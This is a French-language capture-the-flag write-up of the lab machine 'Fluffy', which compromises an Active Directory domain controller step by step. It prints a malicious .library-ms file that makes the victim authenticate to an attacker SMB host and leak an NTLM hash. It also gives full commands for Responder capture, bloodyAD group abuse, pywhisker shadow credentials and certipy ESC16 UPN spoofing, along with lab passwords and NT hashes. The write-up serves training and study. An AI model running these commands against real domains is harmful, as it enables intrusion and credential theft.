Comme c'est souvent le cas dans les tests d'intrusion Windows réels, Nous démarrerons la machine Fluffy avec les identifiants du compte suivant : 

Username: j.fleischman 

Password: J0elTHEM4n1990!

### Nmap 

```powershell
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-05 20:43:29Z)
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2026-07-05T20:45:05+00:00; +6h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:   f5e3ec005fd12a95a76b2fd647264d67
|_SHA-1: 686792305123dcf19352e08141487fef13c76c0a
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldapssl?
|_ssl-date: 2026-07-05T20:45:06+00:00; +6h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:   f5e3ec005fd12a95a76b2fd647264d67
|_SHA-1: 686792305123dcf19352e08141487fef13c76c0a
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2026-07-05T20:45:05+00:00; +6h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:   f5e3ec005fd12a95a76b2fd647264d67
|_SHA-1: 686792305123dcf19352e08141487fef13c76c0a
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2026-07-05T20:45:06+00:00; +6h59m59s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Issuer: commonName=fluffy-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-04-30T16:09:59
| Not valid after:  2106-04-30T16:09:59
| MD5:   f5e3ec005fd12a95a76b2fd647264d67
|_SHA-1: 686792305123dcf19352e08141487fef13c76c0a
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49667/tcp open  msrpc         Microsoft Windows RPC
49693/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49694/tcp open  msrpc         Microsoft Windows RPC
49704/tcp open  msrpc         Microsoft Windows RPC
49710/tcp open  msrpc         Microsoft Windows RPC
49720/tcp open  msrpc         Microsoft Windows RPC
49738/tcp open  tcpwrapped
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required
|_clock-skew: mean: 6h59m58s, deviation: 0s, median: 6h59m58s
| smb2-time: 
|   date: 2026-07-05T20:44:27
|_  start_date: N/A

NSE: Script Post-scanning.
Initiating NSE at 14:45
Completed NSE at 14:45, 0.00s elapsed
Initiating NSE at 14:45
Completed NSE at 14:45, 0.00s elapsed
Initiating NSE at 14:45
Completed NSE at 14:45, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 504.18 seconds
           Raw packets sent: 393432 (17.311MB) | Rcvd: 295 (13.222KB)

```

```powershell

```

- **What is the Fully Qualified Domain Name (FQDN) of the Domain Controller in Certified?**

Il faut comprendre quelLe FQDN est le nom complet d’un machine qui permet de la localiser dans le domaine (**hostname.domaineName.TDL**) 

En se référant à la sortie nmap, la réponse est donc: **DC01.fluffy.htb**

- **What is the name of the PDF file in the SMB share?**
	- On liste les partages disponibles avec les identifiants fournies au début
![](images/image-155.png)
	- Listons le contenu du partages IT
![](images/image-156.png)
	- La réponse ici est donc : **Upgrade_Notice.pdf**
- **From the list of CVEs mentioned in the PDF, which one allows an attacker leak an NTLM hash?**
	- On download le fichier 
![](images/image-157.png)
	- Puis on l’ouvre avec xdg-open
![](images/image-158.png)
	- La réponde est dont : **CVE-2025-24071**, qui est un fichier `.library-ms` malveillant dans un ZIP forçant l'Explorateur Windows à contacter automatiquement un partage SMB distant dès l'extraction (sans ouverture manuelle), déclenchant une authentification NTLM involontaire. L'attaquant capture alors le hash Net-NTLMv2 de la victime via un listener SMB (type Responder), qu'il peut ensuite cracker ou relayer.

- **What user is opening zip files in the **`**IT**`** share?**
	- Ici l’objectifs est de voir qui ouvre le fichier dans le partage IT,
	- En haut nous avons remarqué notre user a le droit d’écriture sur le partage alors un peu uploader notre fichier zip malveillant et lancer un responder en attendant que l’user ne l’ouvre
	- D’abord lancer le responder avec **sudo responder -I tun0 **
	- On prépare le fichier puis on le charge dans le partage
```powershell
cat > .library-ms << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
    <name>@windows.storage.dll,-34582</name>
    <version>6</version>
    <isLibraryPinned>true</isLibraryPinned>
    <iconReference>imageres.dll,-1003</iconReference>
    <templateInfo>
        <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
    </templateInfo>
    <searchConnectorDescriptionList>
        <searchConnectorDescription>
            <isDefaultSaveLocation>true</isDefaultSaveLocation>
            <isSupported>false</isSupported>
            <simpleLocation>
                <url>\\10.10.14.29\share</url>
            </simpleLocation>
        </searchConnectorDescription>
    </searchConnectorDescriptionList>
</libraryDescription>
EOF
```
![](images/image-159.png)
	- On le charge sur le partage 
![](images/image-160.png)
![](images/image-161.png)
	- Il s’agit donc de** p.agila** qui ouvre ce fichier. 
- **What is the p.agila user's password on Fluffy?**
	- On va craquer ce hash en offline pour avoir son mot de passe
![](images/image-162.png)
![](images/image-163.png)
	- Le mot de passe est donc **prometheusx-303** 
- **What ACE does the **`**service account managers**`** group has over the **`**service accounts**`** group?**
	- Explorons les données bloouhound avec les nouveau identifiants de p.agila avec 
```powershell
bloodhound-python -u p.agila -p 'prometheusx-303' -d fluffy.htb -dc DC01.fluffy.htb -ns $target -c All --zip
```
![](images/image-164.png)
	- La réponse est dont lr **GenericAll**
	- Puisque `SERVICE ACCOUNT MANAGERS` a **GenericAll** sur le groupe `SERVICE ACCOUNTS`, et que P.AGILA est membre de ce premier groupe, P.AGILA peut directement s'ajouter comme membre de `SERVICE ACCOUNTS` (GenericAll sur un groupe = droit de modifier l'attribut `member`, donc d'ajouter/retirer des membres).
```powershell
bloodyAD --host $target -d fluffy.htb -u p.agila -p 'prometheusx-303' add groupMember "SERVICE ACCOUNTS" p.agila
```
![](images/image-165.png)
	- P.agila fait partie désormains du groupe service accounts
	- Verifions avec 
```powershell
bloodyAD --host $target -d fluffy.htb -u p.agila -p 'prometheusx-303' get object "SERVICE ACCOUNTS" --attr member
```
![](images/image-166.png)
- **What ACE does the **`**service accounts**`** group has over the **`**winrm_svc**`** user?**
![](images/image-167.png)
	- La réponse est le **GenericWrite**
	- **GenericWrite** sur un compte utilisateur permet d'écrire l'attribut `msDS-KeyCredentialLink `(un attribut d'**Active Directory** qui stocke des **informations de clés publiques** associées à un compte utilisateur ou ordinateur. Il est principalement utilisé pour l'**authentification sans mot de passe**, notamment avec **Windows Hello for Business (WHf)). **Cet attribut sert normalement à Windows Hello for Business pour lier une clé publique à un compte pour l'authentification. En y injectant notre propre paire de clés, on peut demander un TGT Kerberos "au nom de" WINRM_SVC via PKINIT, sans jamais connaître son mot de passe.
	- Etape 1:  S’ajouter au groupe **“SERVICE ACCOUNTS”**
		- Déjà fait précedemment
	- Etape 2: Injecter la Shadow Credential 
		- D’abord Générer un ticket Kerberos  pour que le nouveau membership** p.agila** dans **SERVICE ACCOUNTS** soit pris en compte et l’exporter dans KR5CCNAME et 
```powershell
pywhisker -d fluffy.htb -u p.agila -p 'prometheusx-303' --target winrm_svc --action add
```
![](images/image-168.png)
```powershell
#Résultat
Fichier PFX : jYCyD3c7.pfx
Mot de passe PFX : 4gXe4cyf3VZeyPabiqiG
```

	- Etape 3: Authentification PKINIT + extraction du hash NT
```powershell
krbtime /opt/tools/Certipy/venv/bin/certipy auth -pfx jYCyD3c7.pfx -password '4gXe4cyf3VZeyPabiqiG' -username winrm_svc -domain fluffy.htb -dc-ip $target -debug
```
![](images/image-169.png)
```powershell
#Résultat
Got hash for 'winrm_svc@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:33bd09dcd697600edf6b3a7af4875767
```
	- Connexion avec WinRM
![](images/image-170.png)
- **Which account can the Service Accounts group modify using its GenericWrite permission, and that account also belongs to the Cert Publishers group?**
	- Précédement on a vu qu’il s’agit de CA_SVC@FLUFFY.HTB
![](images/image-171.png)
- **What is the Common Name (CN) of the Certificate Authority (CA) that issues certificates in the Active Directory environment?**
	- Interrongeons l’AD pour le savoir 
![](images/image-172.png)
```powershell
certipy find -u winrm_svc -hashes 'aad3b435b51404eeaad3b435b51404ee:33bd09dcd697600edf6b3a7af4875767' -dc-ip $target -vulnerable
```
![](images/image-173.png)
	- Il s’agit donc de **fluffy-DC01-CA**
	- Explotons à présent le fichier .txt pour voir le template vulénérable
```powershell
   0                                                                                                                                                                                                                                 
     CA Name                             : fluffy-DC01-CA                                                                                                                                                                            
     DNS Name                            : DC01.fluffy.htb                                                                                                                                                                           
     Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb                                                                                                                                                      
     Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874                                                                                                                                                          
     Certificate Validity Start          : 2025-04-17 16:00:16+00:00                                                                                                                                                                 
     Certificate Validity End            : 3024-04-17 16:12:16+00:00                                                                                                                                                                 
     Web Enrollment                                                                                                                                                                                                                  
       HTTP                                                                                                                                                                                                                          
         Enabled                         : False                                                                                                                                                                                     
       HTTPS                                                                                                                                                                                                                         
         Enabled                         : False                                                                                                                                                                                     
     User Specified SAN                  : Disabled                                                                                                                                                                                  
     Request Disposition                 : Issue                                                                                                                                                                                     
     Enforce Encryption for Requests     : Enabled                                                                                                                                                                                   
     Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy                                                                                                                                              
     Disabled Extensions                 : 1.3.6.1.4.1.311.25.2                                                                                                                                                                      
     Permissions                                                                                                                                                                                                                     
       Owner                             : FLUFFY.HTB\Administrators                                                                                                                                                                 
       Access Rights                                                                                                                                                                                                                 
         ManageCa                        : FLUFFY.HTB\Domain Admins                                                                                                                                                                  
                                           FLUFFY.HTB\Enterprise Admins                                                                                                                                                              
                                           FLUFFY.HTB\Administrators                                                                                                                                                                 
         ManageCertificates              : FLUFFY.HTB\Domain Admins                                                                                                                                                                  
                                           FLUFFY.HTB\Enterprise Admins                                                                                                                                                              
                                           FLUFFY.HTB\Administrators                                                                                                                                                                 
         Enroll                          : FLUFFY.HTB\Cert Publishers                                                                                                                                                                
                                           FLUFFY.HTB\Administrators                                                                                                                                                                 
         Read                            : FLUFFY.HTB\Administrators                                                                                                                                                                 
 Certificate Templates                   : [!] Could not find any certificate templates                                                                                                                                              
~                                                                                      
```
	- **Enroll** n'est accordé qu'à `Cert Publishers` et `Administrators` — donc pour énumérer/énoller sur des templates, il faudrait être dans l'un de ces groupes
	- `winrm_svc`, qui n'a pas assez de visibilité/droits pour lister les templates liés à cette CA spécifiquemen
	- L’objectifs est maintenant de compromettre Cert Publishers
![](images/image-174.png)
	- Etape 1: S’assurer que p.agila fait toujours partie de Service Account et dispose d’un ticker valide
![](images/image-175.png)
	- Etape 2: Shadow Credentials sur CA_SVC via pywhisker
![](images/image-176.png)
	- Etape 3: Authentification PKINIT avec certipy pour récupérer le hash NT
![](images/image-177.png)
	- Search now les templaces vulnérables avec le compte ca_svc
![](images/image-178.png)
	- Contenue du fichier
```powershell
Certificate Authorities                                                                                                                                                                                                             
   0                                                                                                                                                                                                                                 
     CA Name                             : fluffy-DC01-CA                                                                                                                                                                            
     DNS Name                            : DC01.fluffy.htb                                                                                                                                                                           
     Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb                                                                                                                                                      
     Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874                                                                                                                                                          
     Certificate Validity Start          : 2025-04-17 16:00:16+00:00                                                                                                                                                                 
     Certificate Validity End            : 3024-04-17 16:12:16+00:00                                                                                                                                                                 
     Web Enrollment                                                                                                                                                                                                                  
       HTTP                                                                                                                                                                                                                          
         Enabled                         : False                                                                                                                                                                                     
       HTTPS                                                                                                                                                                                                                         
         Enabled                         : False                                                                                                                                                                                     
     User Specified SAN                  : Disabled                                                                                                                                                                                  
     Request Disposition                 : Issue                                                                                                                                                                                     
     Enforce Encryption for Requests     : Enabled                                                                                                                                                                                   
     Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy                                                                                                                                              
     Disabled Extensions                 : 1.3.6.1.4.1.311.25.2                                                                                                                                                                      
     Permissions                                                                                                                                                                                                                     
       Owner                             : FLUFFY.HTB\Administrators                                                                                                                                                                 
       Access Rights                                                                                                                                                                                                                 
         ManageCa                        : FLUFFY.HTB\Domain Admins                                                                                                                                                                  
                                           FLUFFY.HTB\Enterprise Admins                                                                                                                                                              
                                           FLUFFY.HTB\Administrators                                                                                                                                                                 
         ManageCertificates              : FLUFFY.HTB\Domain Admins                                                                                                                                                                  
                                           FLUFFY.HTB\Enterprise Admins                                                                                                                                                              
                                           FLUFFY.HTB\Administrators                                                                                                                                                                 
         Enroll                          : FLUFFY.HTB\Cert Publishers                                                                                                                                                                
                                           FLUFFY.HTB\Administrators                                                                                                                                                                 
         Read                            : FLUFFY.HTB\Administrators                                                                                                                                                                 
     [!] Vulnerabilities                                                                                                                                                                                                             
       ESC16                             : Security Extension is disabled.                                                                                                                                                           
     [*] Remarks                                                                                                                                                                                                                     
       ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.                                                                                            
 Certificate Templates                   : [!] Could not find any certificate templates           
```
	- Cette fois on obtient une vraie vulnérabilité détectée : **ESC16**.(ESC16 fait référence à un défaut de configuration dans Active Directory Certificate Services (AD CS) où l’autorité de certification (CA) est configurée pour omettre l’extension (OID : ) de tous les certificats émis. Cette extension, introduite lors des récentes mises à jour Windows, joue un rôle crucial en liant de manière sécurisée les certificats aux comptes utilisateurs ou ordinateurs via leurs identifiants de sécurité uniques (SID).`szOID_NTDS_CA_SECURITY_EXT1.3.6.1.4.1.311.25.2)`
		- **Etape 1**: En utilisant les identifiants de **p.agila** , nous modifions `userPrincipalName` de **ca_svc** pour qu’il se fasse passer pour un autre utilisateur (l’administrateur)
```powershell
certipy account update -username "p.agila@fluffy.htb" -p "prometheusx-303"  -user ca_svc -upn 'administrator'
```
![](images/image-179.png)
		- Vérifions la mise à jour de l’attribut
```powershell
certipy account read -username "p.agila@fluffy.htb" -p "prometheusx-303"  -user ca_svc
```
![](images/image-180.png)
		- Il bien administrateur
		- **Etape 2: **On demande un un certificat en tant que administrateur
![](images/image-181.png)
		- **Etape 3:** Annulons  le changement UPN
```powershell
certipy req -u 'ca_svc' -hashes aad3b435b51404eeaad3b435b51404ee:ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip $target -target 'dc01.fluffy.htb' -ca 'fluffy-DC01-CA' -template 'User'
```
```powershell
certipy account update -username "p.agila@fluffy.htb" -p "prometheus-303" -user ca_svc -upn "ca_svc@fluffy.htb" 
```
![](images/image-182.png)
		- **Etape 4: **Authentification à l’aide du certificat volé. Comme la Security Extension est désactivée, le certificat obtenu peut être utilisé pour s'authentifier en tant que l'UPN falsifié → donc en tant qu'Administrator
```powershell
krbtime /opt/tools/Certipy/venv/bin/certipy auth -pfx administrator.pfx -domain 'fluffy.htb' -dc-ip $target
```
![](images/image-183.png)
		- Nous avons le hash NT de l’admin et on peut donc se connecter sur le DC via WinRM
![](images/image-184.png)
	- Et voilà. 
![](images/image-185.png)
    NB: Les points qui m’ont beaucoup bloqué sur cette machine c’est le fait que p.agila se fait supprimer à chaque fois du groupe service account, et mon hologe qui n’est pas synchro avec celle du DC. 
    Writeup Réalisé Par **Mathurin AMDOU** alias Noshut